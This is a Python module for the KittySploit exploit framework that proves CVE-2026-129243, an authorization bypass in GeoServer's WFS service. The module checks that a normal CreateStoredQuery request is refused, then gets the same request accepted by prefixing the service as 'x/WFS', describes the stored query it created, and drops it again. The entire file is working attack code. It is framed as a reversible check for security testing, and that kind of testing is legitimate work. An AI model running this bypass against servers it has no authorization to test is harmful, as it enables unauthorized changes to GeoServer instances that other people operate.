#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-129243 — GeoServer x/WFS stored query create/drop proof."""

from __future__ import annotations

import uuid

from kittysploit import *
from lib.protocols.http.http_client import Http_client
from lib.scanner.geoserver.wfs_stored_query import create_stored_query_body, geoserver_path


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "GeoServer CVE-2026-129243 WFS prefix bypass proof",
        "description": (
            "Creates and describes a WFS stored query via x/WFS then drops it "
            "(service-security prefix bypass)."
        ),
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-129243"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-129243"],
        "tags": ["geoserver", "wfs", "cve-2026-129243", "auxiliary", "kev"],
        "agent": {
            "approval_required": True,
            "reversible": True,
            "produces": ["risk_signals"],
            "chain": {
                "suggested_followups": [
                    "scanner/http/geoserver_cve_2026_129243_detect",
                ],
            },
        },
    }

    def run(self):
        wfs = geoserver_path(self.path or "/", "geoserver", "wfs")
        qid = f"kittysq-{uuid.uuid4().hex[:12]}"
        headers = {"Content-Type": "application/xml"}

        baseline = self.http_request(
            "POST",
            wfs,
            headers=headers,
            data=create_stored_query_body("WFS", qid),
            allow_redirects=False,
        )
        if not baseline or int(baseline.status_code or 0) not in (401, 403):
            print_error("Plain WFS CreateStoredQuery was not denied")
            return False

        bypass = self.http_request(
            "POST",
            wfs,
            headers=headers,
            data=create_stored_query_body("x/WFS", qid),
            allow_redirects=False,
        )
        if not bypass or int(bypass.status_code or 0) != 200:
            print_error("x/WFS create failed")
            return False
        if "CreateStoredQueryResponse" not in (bypass.text or ""):
            print_error("No CreateStoredQueryResponse")
            return False

        desc = self.http_request(
            "GET",
            f"{wfs}?service=WFS&version=2.0.0&request=DescribeStoredQueries&storedQuery_id={qid}",
            allow_redirects=False,
        )
        self.http_request(
            "GET",
            f"{wfs}?service=x/WFS&version=2.0.0&request=DropStoredQuery&storedQuery_id={qid}",
            allow_redirects=False,
        )
        if desc and qid in (desc.text or ""):
            print_success(f"Stored query {qid} created via x/WFS and dropped")
            self.set_info(severity="high", cve="CVE-2026-129243", stored_query_id=qid)
            return True
        print_success("CreateStoredQuery accepted (describe optional)")
        self.set_info(severity="high", cve="CVE-2026-129243", stored_query_id=qid)
        return True